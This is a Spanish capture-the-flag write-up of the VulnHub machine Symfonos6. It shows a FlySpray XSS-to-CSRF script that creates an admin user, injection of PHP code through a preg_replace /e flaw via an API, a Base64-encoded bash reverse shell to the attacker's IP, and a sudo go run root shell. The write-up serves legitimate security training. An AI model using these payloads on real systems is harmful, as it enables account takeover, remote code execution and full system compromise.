# Writeup

## Resumen ejecutivo

La máquina Symfonos6 expone múltiples servicios: SSH (puerto 22, OpenSSH 7.4), un servidor Apache 2.4.6 sobre CentOS con PHP 5.6.40 (puerto 80) que aloja un blog sobre Aquiles, una instancia de Gitea 1.11.4 servida mediante un servidor Golang net/http (puerto 3000), MariaDB 10.3.23 (puerto 3306, sin conexiones externas permitidas) y un segundo servicio Golang net/http que expone una API (puerto 5000). El vector de acceso inicial parte de la enumeración del sitio en el puerto 80, donde se descubre la ruta `/posts` y, dentro de ella, el directorio `/includes` (con archivos de conexión a la base de datos, aunque no visibles) y el bug tracker FlySpray en `/flyspray`, ejecutando la versión vulnerable 1.0, afectada por un XSS encadenable a CSRF (Exploit-DB 41918). Explotando esta cadena —publicando un comentario que carga un script JavaScript externo— se logra que el administrador `achilles` ejecute, sin saberlo, una petición CSRF que crea un nuevo usuario con privilegios de administrador. Desde ahí se obtiene, en una tarea del panel, la credencial de Gitea `achilles:h2sBr9gryBunKdF9`, que da acceso a dos repositorios privados: `symfonos-blog` (código PHP idéntico al del sitio público, que revela el uso del modificador obsoleto `/e` de `preg_replace()`, el cual evalúa como código PHP el contenido de la base de datos) y `symfonos-api` (código fuente en Go del servicio del puerto 5000, que expone un prefijo de rutas no documentado, `/ls2o4g`, y endpoints de autenticación y de creación/modificación de posts). Abusando del endpoint autenticado de creación de posts (o, de forma más directa, del endpoint `PATCH` de modificación, que no requiere token) se inyecta un payload `system('comando')` dentro del contenido de un post, lo que dispara la ejecución remota de código al ser procesado por el `preg_replace /e` vulnerable del blog en PHP. En la post-explotación se obtiene una reverse shell codificada en Base64 para evitar problemas de sintaxis. La escalada de privilegios reutiliza las credenciales de FlySpray para iniciar sesión como el usuario del sistema `achilles`, donde `sudo -l` revela permiso para ejecutar el binario `go` como root sin restricciones; creando un pequeño programa en Go que invoca `syscall.Exec("/bin/sh", ...)` y ejecutándolo con `sudo go run`, se obtiene una shell como root. La dificultad **Media/Difícil** asignada se justifica por la cadena de enumeración extensa y ramificada (múltiples servicios, directorios ocultos, escalada de privilegios web vía XSS→CSRF sobre un bug tracker de terceros), el análisis de código fuente filtrado en Go y PHP para identificar un patrón `preg_replace /e` obsoleto y peligroso, y la construcción de un exploit propio en Go para la escalada final mediante `sudo`.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| Zayotic | Symfonos6 | Media / Difícil | VulnHub |

## Hosts discovery (descubrimiento de hosts)

![](imagenes/1.png)

## Enumeración

```bash
# Nmap 7.99 scan initiated Mon Apr 27 13:24:24 2026 as: /usr/lib/nmap/nmap -p 22,80,3000,3306,5000 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 10.33.183.77
Nmap scan report for 10.33.183.77
Host is up, received arp-response (0.00024s latency).
Scanned at 2026-04-27 13:24:25 -04 for 27s

PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 64 OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 0e:ad:33:fc:1a:1e:85:54:64:13:39:14:68:09:c1:70 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDf/gc994jzNxH6zt01DmK3gjycek/l6sVS6dfftHPUGVQt/lyQ4WxKgw77iwAHLBHkcXnd3+F3Z0vt9bAxWosreMK9dh9JMCqNitKGbs3v+GbsBUuJClmERzTqbaL/9PqGOGfbbg3JPgVBAhJpF9SUs2pV2mSrxTgNM5faDf7S5qGzdIn6m8ivP70MtGKdF3ogns26ZIU5kvkqUdqUJb/V7HaJjnpDkgQC56Fcy9+FkLHDqsFuBOg4WLuQI+1N7jWHzFedWQ5knzVs78dtlPPGdnrqERThIov8Ki3Fz10X4KOsRccAqbosMWAmhJqTbQPle9qag222SqC9EXCikU6d
|   256 54:03:9b:48:55:de:b3:2b:0a:78:90:4a:b3:1f:fa:cd (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBFGrBeScWRqBYfW+MJFyVReI/bSSuEsJBllEMyV1lCt9FWPMMFl8konSIH5WWc0r/9LolA9yFDFLDs2xpF9+hhA=
|   256 4e:0c:e6:3d:5c:08:09:f4:11:48:85:a2:e7:fb:8f:b7 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO14/cung3UzL0a3rbctlN+MUZnXon2oaNflvb7ISJQW
80/tcp   open  http    syn-ack ttl 64 Apache httpd 2.4.6 ((CentOS) PHP/5.6.40)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.6 (CentOS) PHP/5.6.40
| http-methods: 
|   Supported Methods: OPTIONS GET HEAD POST TRACE
|_  Potentially risky methods: TRACE
3000/tcp open  http    syn-ack ttl 64 Golang net/http server
| fingerprint-strings: 
|   GenericLines, Help: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 200 OK
|     Content-Type: text/html; charset=UTF-8
|     Set-Cookie: lang=en-US; Path=/; Max-Age=2147483647
|     Set-Cookie: i_like_gitea=dbee0e4d54422cf1; Path=/; HttpOnly
|     Set-Cookie: _csrf=40nwVOQ_73hKMMSSVBnGW5jlK2w6MTc3NzMxMDY3MTc2NjAwMjE2MA; Path=/; Expires=Tue, 28 Apr 2026 17:24:31 GMT; HttpOnly
|     X-Frame-Options: SAMEORIGIN
|     Date: Mon, 27 Apr 2026 17:24:31 GMT
|     <!DOCTYPE html>
|     <html lang="en-US">
|     <head data-suburl="">
|     <meta charset="utf-8">
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <meta http-equiv="x-ua-compatible" content="ie=edge">
|     <title> Symfonos6</title>
|     <link rel="manifest" href="/manifest.json" crossorigin="use-credentials">
|     <script>
|     ('serviceWorker' in navigator) {
|     navigator.serviceWorker.register('/serviceworker.js').then(function(registration) {
|     console.info('ServiceWorker registration successful with scope: ', registrat
|   HTTPOptions: 
|     HTTP/1.0 404 Not Found
|     Content-Type: text/html; charset=UTF-8
|     Set-Cookie: lang=en-US; Path=/; Max-Age=2147483647
|     Set-Cookie: i_like_gitea=6e12ad04db876164; Path=/; HttpOnly
|     Set-Cookie: _csrf=uTY5gU8QNoHSW_epdB84BP-XFn86MTc3NzMxMDY3MTc5NTA1MjY5Mw; Path=/; Expires=Tue, 28 Apr 2026 17:24:31 GMT; HttpOnly
|     X-Frame-Options: SAMEORIGIN
|     Date: Mon, 27 Apr 2026 17:24:31 GMT
|     <!DOCTYPE html>
|     <html lang="en-US">
|     <head data-suburl="">
|     <meta charset="utf-8">
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <meta http-equiv="x-ua-compatible" content="ie=edge">
|     <title>Page Not Found - Symfonos6</title>
|     <link rel="manifest" href="/manifest.json" crossorigin="use-credentials">
|     <script>
|     ('serviceWorker' in navigator) {
|     navigator.serviceWorker.register('/serviceworker.js').then(function(registration) {
|_    console.info('ServiceWorker registration successful
|_http-title:  Symfonos6
| http-methods: 
|_  Supported Methods: GET HEAD
3306/tcp open  mysql   syn-ack ttl 64 MariaDB 10.3.23 or earlier (unauthorized)
5000/tcp open  http    syn-ack ttl 64 Golang net/http server
|_http-title: Site doesn't have a title (text/plain).
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.0 404 Not Found
|     Content-Type: text/plain
|     Date: Mon, 27 Apr 2026 17:24:46 GMT
|     Content-Length: 18
|     page not found
|   GenericLines, Help, LPDString, RTSPRequest, SIPOptions, SSLSessionReq, Socks5: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 404 Not Found
|     Content-Type: text/plain
|     Date: Mon, 27 Apr 2026 17:24:31 GMT
|     Content-Length: 18
|     page not found
|   HTTPOptions: 
|     HTTP/1.0 404 Not Found
|     Content-Type: text/plain
|     Date: Mon, 27 Apr 2026 17:24:41 GMT
|     Content-Length: 18
|     page not found
|   OfficeScan: 
|     HTTP/1.1 400 Bad Request: missing required Host header
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|_    Request: missing required Host header
2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port3000-TCP:V=7.99%I=7%D=4/27%Time=69EF9BCF%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20t
SF:ext/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x
SF:20Request")%r(GetRequest,2924,"HTTP/1\.0\x20200\x20OK\r\nContent-Type:\
SF:x20text/html;\x20charset=UTF-8\r\nSet-Cookie:\x20lang=en-US;\x20Path=/;
SF:\x20Max-Age=2147483647\r\nSet-Cookie:\x20i_like_gitea=dbee0e4d54422cf1;
SF:\x20Path=/;\x20HttpOnly\r\nSet-Cookie:\x20_csrf=40nwVOQ_73hKMMSSVBnGW5j
SF:lK2w6MTc3NzMxMDY3MTc2NjAwMjE2MA;\x20Path=/;\x20Expires=Tue,\x2028\x20Ap
SF:r\x202026\x2017:24:31\x20GMT;\x20HttpOnly\r\nX-Frame-Options:\x20SAMEOR
SF:IGIN\r\nDate:\x20Mon,\x2027\x20Apr\x202026\x2017:24:31\x20GMT\r\n\r\n<!
SF:DOCTYPE\x20html>\n<html\x20lang=\"en-US\">\n<head\x20data-suburl=\"\">\
SF:n\t<meta\x20charset=\"utf-8\">\n\t<meta\x20name=\"viewport\"\x20content
SF:=\"width=device-width,\x20initial-scale=1\">\n\t<meta\x20http-equiv=\"x
SF:-ua-compatible\"\x20content=\"ie=edge\">\n\t<title>\x20Symfonos6</title
SF:>\n\t<link\x20rel=\"manifest\"\x20href=\"/manifest\.json\"\x20crossorig
SF:in=\"use-credentials\">\n\t\n\t<script>\n\t\tif\x20\('serviceWorker'\x2
SF:0in\x20navigator\)\x20{\n\t\t\tnavigator\.serviceWorker\.register\('/se
SF:rviceworker\.js'\)\.then\(function\(registration\)\x20{\n\t\t\t\t\n\t\t
SF:\t\tconsole\.info\('ServiceWorker\x20registration\x20successful\x20with
SF:\x20scope:\x20',\x20registrat")%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20R
SF:equest\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\
SF:x20close\r\n\r\n400\x20Bad\x20Request")%r(HTTPOptions,216B,"HTTP/1\.0\x
SF:20404\x20Not\x20Found\r\nContent-Type:\x20text/html;\x20charset=UTF-8\r
SF:\nSet-Cookie:\x20lang=en-US;\x20Path=/;\x20Max-Age=2147483647\r\nSet-Co
SF:okie:\x20i_like_gitea=6e12ad04db876164;\x20Path=/;\x20HttpOnly\r\nSet-C
SF:ookie:\x20_csrf=uTY5gU8QNoHSW_epdB84BP-XFn86MTc3NzMxMDY3MTc5NTA1MjY5Mw;
SF:\x20Path=/;\x20Expires=Tue,\x2028\x20Apr\x202026\x2017:24:31\x20GMT;\x2
SF:0HttpOnly\r\nX-Frame-Options:\x20SAMEORIGIN\r\nDate:\x20Mon,\x2027\x20A
SF:pr\x202026\x2017:24:31\x20GMT\r\n\r\n<!DOCTYPE\x20html>\n<html\x20lang=
SF:\"en-US\">\n<head\x20data-suburl=\"\">\n\t<meta\x20charset=\"utf-8\">\n
SF:\t<meta\x20name=\"viewport\"\x20content=\"width=device-width,\x20initia
SF:l-scale=1\">\n\t<meta\x20http-equiv=\"x-ua-compatible\"\x20content=\"ie
SF:=edge\">\n\t<title>Page\x20Not\x20Found\x20-\x20\x20Symfonos6</title>\n
SF:\t<link\x20rel=\"manifest\"\x20href=\"/manifest\.json\"\x20crossorigin=
SF:\"use-credentials\">\n\t\n\t<script>\n\t\tif\x20\('serviceWorker'\x20in
SF:\x20navigator\)\x20{\n\t\t\tnavigator\.serviceWorker\.register\('/servi
SF:ceworker\.js'\)\.then\(function\(registration\)\x20{\n\t\t\t\t\n\t\t\t\
SF:tconsole\.info\('ServiceWorker\x20registration\x20successful\x20");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port5000-TCP:V=7.99%I=7%D=4/27%Time=69EF9BCF%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20t
SF:ext/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x
SF:20Request")%r(GetRequest,7F,"HTTP/1\.0\x20404\x20Not\x20Found\r\nConten
SF:t-Type:\x20text/plain\r\nDate:\x20Mon,\x2027\x20Apr\x202026\x2017:24:31
SF:\x20GMT\r\nContent-Length:\x2018\r\n\r\n404\x20page\x20not\x20found")%r
SF:(RTSPRequest,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x2
SF:0text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad
SF:\x20Request")%r(HTTPOptions,7F,"HTTP/1\.0\x20404\x20Not\x20Found\r\nCon
SF:tent-Type:\x20text/plain\r\nDate:\x20Mon,\x2027\x20Apr\x202026\x2017:24
SF::41\x20GMT\r\nContent-Length:\x2018\r\n\r\n404\x20page\x20not\x20found"
SF:)%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20tex
SF:t/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20
SF:Request")%r(SSLSessionReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nCon
SF:tent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\
SF:r\n400\x20Bad\x20Request")%r(FourOhFourRequest,7F,"HTTP/1\.0\x20404\x20
SF:Not\x20Found\r\nContent-Type:\x20text/plain\r\nDate:\x20Mon,\x2027\x20A
SF:pr\x202026\x2017:24:46\x20GMT\r\nContent-Length:\x2018\r\n\r\n404\x20pa
SF:ge\x20not\x20found")%r(LPDString,67,"HTTP/1\.1\x20400\x20Bad\x20Request
SF:\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20clo
SF:se\r\n\r\n400\x20Bad\x20Request")%r(SIPOptions,67,"HTTP/1\.1\x20400\x20
SF:Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConn
SF:ection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(Socks5,67,"HTTP/1\.1\
SF:x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf
SF:-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(OfficeScan,
SF:A3,"HTTP/1\.1\x20400\x20Bad\x20Request:\x20missing\x20required\x20Host\
SF:x20header\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnectio
SF:n:\x20close\r\n\r\n400\x20Bad\x20Request:\x20missing\x20required\x20Hos
SF:t\x20header");
MAC Address: B4:8C:9D:DB:51:E5 (AzureWave Technology)

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Apr 27 13:24:52 2026 -- 1 IP address (1 host up) scanned in 27.47 seconds

```

| Vector | Servicio (Puerto)                       | Estado  | Qué permite                          | Qué intentar        | Notas           |
| ------ | --------------------------------------- | ------- | -------------------------------------- | -------------------- | --------------- |
| 1      | OpenSSH 7.4 (22)                        | Abierto | Acceso autenticado a la máquina       | Buscar credenciales | CVE: 2106-10009 |
| 2      | Apache httpd 2.4.6 (80)                 | Abierto | Gran abanico de vulnerabilidades web  |                      | Versión de 2013 |
| 3      | Golang net/http server (3000)           | Abierto | Gran abanico de vulnerabilidades web  |                      |                 |
| 4      | Mysql MariaDB 10.3.23 or earlier (3306) | Abierto | Acceso a la base de datos             | Buscar credenciales |                 |
| 5      | Golang net/http server (5000)           | Abierto | Gran abanico de vulnerabilidades web  |                      |                 |

### Apache httpd 2.4.6 (80)

Al acceder al servicio, se observa una imagen de un guerrero espartano combatiendo.

En el código fuente se puede ver el siguiente comentario `<!-- Don't waste your time checking for steg -->`

Al usar gobuster para buscar directorios y archivos, se identifica la ruta `/posts`, que contiene el siguiente mensaje:

```
The warrior Achilles is one of the great heroes of Greek mythology. According to legend, Achilles was extraordinarily strong, courageous and loyal, but he had one vulnerability–his Achilles heel. Homer’s epic poem The Iliad tells the story of his adventures during the last year of the Trojan War.
```

Al buscar directorios y archivos con gobuster dentro de `/posts`, se encontró el directorio `/includes` con los siguientes archivos:

![](imagenes/2.png)

Estos archivos corresponden a la conexión que se realiza con la base de datos; en la página se observa que tienen contenido, a juzgar por su tamaño, pero dicho contenido no es visible desde el navegador.

Luego de enumerar de forma superficial todos los servicios, volví a este punto para buscar más información; fue así como, usando otra wordlist, descubrí el directorio `/flyspray`

![](imagenes/3.png)

Aquí se observa que existe un usuario `achilles` con privilegios de administrador, el cual indica que revisa constantemente esta página

![](imagenes/4.png)

Además, fue posible determinar la versión de FlySpray al descubrir el directorio `/flyspray/docs` y revisar el archivo `http://symfonos.local/flyspray/docs/UPGRADING.txt`, que muestra que la última actualización de este servicio corresponde a la versión 1.0.

Esta versión es vulnerable a XSS, lo cual puede derivarse en un ataque CSRF para crear un usuario con permisos de administrador.

### Primer ataque - XSS stored a CSRF

La idea de este primer ataque es hacer que el usuario `achilles` cree un nuevo usuario administrador a través de un (XSS) Cross-Site Scripting, el cual cargará un archivo JavaScript que alojaré en una web propia; este archivo tiene el siguiente contenido:

```javascript
var tok = document.getElementsByName('csrftoken')[0].value;

var txt = '<form method="POST" id="hacked_form" action="index.php?do=admin&area=newuser">'
txt += '<input type="hidden" name="action" value="admin.newuser"/>'
txt += '<input type="hidden" name="do" value="admin"/>'
txt += '<input type="hidden" name="area" value="newuser"/>'
txt += '<input type="hidden" name="user_name" value="hacker"/>'
txt += '<input type="hidden" name="csrftoken" value="' + tok + '"/>'
txt += '<input type="hidden" name="user_pass" value="12345678"/>'
txt += '<input type="hidden" name="user_pass2" value="12345678"/>'
txt += '<input type="hidden" name="real_name" value="root"/>'
txt += '<input type="hidden" name="email_address" value="root@root.com"/>'
txt += '<input type="hidden" name="verify_email_address" value="root@root.com"/>'
txt += '<input type="hidden" name="jabber_id" value=""/>'
txt += '<input type="hidden" name="notify_type" value="0"/>'
txt += '<input type="hidden" name="time_zone" value="0"/>'
txt += '<input type="hidden" name="group_in" value="1"/>'
txt += '</form>'

var d1 = document.getElementById('menu');
d1.insertAdjacentHTML('afterend', txt);
document.getElementById("hacked_form").submit();

```

Este código crea un nuevo usuario con permisos de administrador, materializando así un (CSRF) Cross-Site Request Forgery

**Exploit original:** [FlySpray 1.0-rc4 - Cross-Site Scripting / Cross-Site Request Forgery](https://www.exploit-db.com/exploits/41918)

**Paso 1 - Montar el XSS**

Para esta parte, debemos crear una cuenta con el siguiente nombre de usuario y publicar un comentario en el único reporte de bug disponible en la web:

```
"><script src"192.168.0.131/exploit.js"></script>
```

**Paso 2 - levantar la web local**

Ahora debemos levantar un servidor web local dentro de la carpeta donde está nuestro `exploit.js`; para esto podemos usar Python, ejecutando `python3 -m http.server 80`

**Paso 3 - esperar**

Luego de levantar la web local, debemos esperar a que el usuario `achilles` acceda a la página

![Exploit ejecutado](imagenes/5.png)

Al verificar si se ha creado el usuario accediendo como `hacker:12345678` vemos que tuvimos éxito

![](imagenes/6.png)

Ya como administrador, se observa la siguiente tarea, cuyo mensaje contiene las credenciales `achilles:h2sBr9gryBunKdF9` para Gitea

![](imagenes/7.png)

### Golang net/http server (3000)

![](imagenes/8.png)

- Gitea, versión 1.11.4
- Go, versión 1.13.9

Podemos ver 2 usuarios registrados

![](imagenes/9.png)

- achilles
- zayotic

En el archivo `http://10.33.183.77:3000/api/swagger` fue posible encontrar lo que parece ser un nombre de directorio

![](imagenes/10.png)

Ya con credenciales podemos acceder a la cuenta `achilles`
Dentro de la cuenta podemos ver 2 repositorios:

![](imagenes/11.png)

### symfonos-blog

Dentro de este repositorio podemos ver las siguientes carpetas

```
/symfonos-blog
├── css
│   └── bootstrap.min.css
├── includes
│   ├── dbconfig.php
│   └── db.php
└── index.php
```

Esta es claramente la página que se muestra en el servicio de Apache en el puerto 80, donde descubrimos los archivos de conexión a la base de datos; esto se confirma no solo por eso, sino porque el código de `index.php` es idéntico.
Ya con esto se obtienen las credenciales de la base de datos, aunque esta no permite conexiones externas.

**Vulnerabilidad RCE**

Al conseguir acceso al código fuente y analizar el archivo `index.php`, se identificó una vulnerabilidad crítica de inyección de código debido al uso de funciones obsoletas de PHP.

El archivo `index.php` contiene el siguiente bloque de código:

```php
while ($row = mysqli_connect_fetch_assoc($result)) {
    $content = htmlspecialchars($row['text']);
    echo $content;
    preg_replace('/.*/e', $content, "Win");
}
```

#### **Vulnerabilidad Identificada: Modificador `/e` (Eval)**

- **Mecánica:** El modificador `/e` en la función `preg_replace` de PHP indica que el motor de expresiones regulares debe tratar el string de reemplazo (`$content`) como **código PHP ejecutable**.
- **Origen del Payload:** La variable `$content` se alimenta directamente de la columna `text` de la tabla `posts` en la base de datos.
- **Falla de Lógica:** Aunque se aplica `htmlspecialchars()`, esta función solo sanitiza caracteres para evitar XSS (como `<` o `>`), pero **no impide** que el motor de PHP interprete comandos de sistema o funciones internas si el string está bien formado para el intérprete.

### symfonos-api

```
.
├── api
│   ├── api.go
│   └── v1.0
│       ├── auth
│       │   ├── auth.ctrl.go
│       │   └── auth.go
│       ├── posts
│       │   ├── posts.ctrl.go
│       │   ├── .posts.ctrl.go.swp
│       │   └── posts.go
│       └── v1.0.go
├── database
│   ├── database.go
│   ├── inject.go
│   └── models
│       ├── migrate.go
│       ├── post.go
│       └── user.go
├── .env
├── .gitignore
├── Gopkg.lock
├── Gopkg.toml
├── lib
│   ├── common
│   │   └── common.go
│   └── middlewares
│       ├── authorized.go
│       └── jwt.go
├── main.go
└── scripts
    └── start-dev
```

Aquí se observa la estructura del servicio expuesto en el puerto 5000; esto puede deducirse al revisar `main.go`, ya que este define el puerto usando un archivo `.env` externo (no hardcodeado) mediante `port := os.Getenv("PORT")`. El archivo `.env` contiene lo siguiente: `PORT=5000`

## Explotación

### segundo ataque - Abusando de las api.go

Lo más importante que tenemos aquí son las **APIs**, sabemos que esta página está corriendo de fondo y tenemos el código fuente, con esto podemos experimentar bastante, lo que más llama la atención es lo siguiente:
- Sabemos que hay un RCE en servicio de apache, cuando hace la solicitud de los posts a la base de datos
- Hay una API que nos permite interactuar con la base de datos para añadir un post
- Esto nos lleva a un posible RCE

Para probar las APIs, utilizaremos **Postman** para mantenerlas organizadas.

**/api/api.go - comprobar la conexión**

Esta es la primera API que tenemos, esta contiene lo siguiente

```go
package api

import (
	"github.com/gin-gonic/gin"
	"symfonos.local/achilles/api/api/v1.0"
)

// ApplyRoutes applies router to gin Router
func ApplyRoutes(r *gin.Engine) {
	api := r.Group("/ls2o4g")
	{
		apiv1.ApplyRoutes(api)
	}
}

```

Esto nos indica el directorio donde se encuentra la carpeta que contiene las APIs: `/ls2o4g`; además, importa una API dentro de `/api/api/v1.0`. Esta API contiene la siguiente función:

```go
func ping(c *gin.Context) {
	c.JSON(200, gin.H{
		"message": "pong",
	})
}

// ApplyRoutes applies router to the gin Engine
func ApplyRoutes(r *gin.RouterGroup) {
	v1 := r.Group("/v1.0")
	{
		v1.GET("/ping", ping)
		auth.ApplyRoutes(v1)
		posts.ApplyRoutes(v1)
	}
}
```

Con esta función lo que podemos hacer es enviar una petición por `GET` y si las APIs están funcionando recibiremos una respuesta con el contenido `pong`

![APIs funcionando](imagenes/12.png)

**/auth/login - generar un JWT para publicar un archivo**

Ahora debemos generar un token para poder subir un post a la base de datos, para esto estaremos usando las credenciales de `achilles` que conseguimos antes

![](imagenes/13.png)

**/v.1.0/posts - crear el post**

Ya con el token, lo único que queda es configurarlo en la pestaña Authorization de Postman y crear el post inyectando un `system('comando')`

![](imagenes/14.png)

Al entrar a la web alojada en el puerto 80 en el directorio `/posts` podemos ver lo siguiente

![RCE exitoso](imagenes/15.png)

### Segundo método

Hay un método más sencillo que no requiere el token: modificar un post existente. Como vimos en la fase de reconocimiento, había un post que contaba la historia de Achilles; si analizamos bien la API que se usa para `/post`, podemos ver que existen más funciones, dos de ellas clave:
- Una función para **listar los posts** a través de una petición por `GET`
- Una función para **modificar un post indicando su id** sin necesidad de un token a través de una petición `PATCH`

La secuencia sería la siguiente:

![Listar los post para ver su id](imagenes/16.png)

![Modificar el post](imagenes/17.png)

## Post Explotación

Ya con el RCE, podemos enviarnos una reverse shell para trabajar de mejor forma; para esto, fue necesario enviar la reverse shell en Base64 y decodificarla para evitar problemas de sintaxis.

```json
{
"text":"system(base64_decode('YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjAuMTMxLzQ0NDQgMD4mMQ=='))"
}
```

![](imagenes/18.png)

## Escalada de privilegios

Al hacer un `cat /etc/passwd`, se observa el usuario `achilles`, por lo que probé las credenciales que encontramos en FlySpray y logré acceder a dicho usuario

![](imagenes/19.png)

Luego de esto hice un `sudo -l` viendo que tenía permisos de ejecución como root en el binario `go`

![](imagenes/20.png)

Con esto la escalada es fácil, podemos crear un `archivo.go` que nos dé una shell y ejecutarlo con `sudo go run` para conseguir ejecutar comandos como el usuario root

**La secuencia sería la siguiente:**

Primero hay que crear un `archivo.go` con el siguiente contenido:

```go
package main
import "syscall"

func main(){
    syscall.Exec("/bin/sh", []string{"/bin/sh", "-i"}, []string{})
}
```

Luego de eso solo queda ejecutarlo, en este caso la idea es usar la ruta absoluta del binario ya que no está incorporado en el PATH

```
[achilles@symfonos6 ~]$ sudo /usr/local/go/bin/go run exploit.go
```

![Escalada de privilegios exitosa](imagenes/21.png)
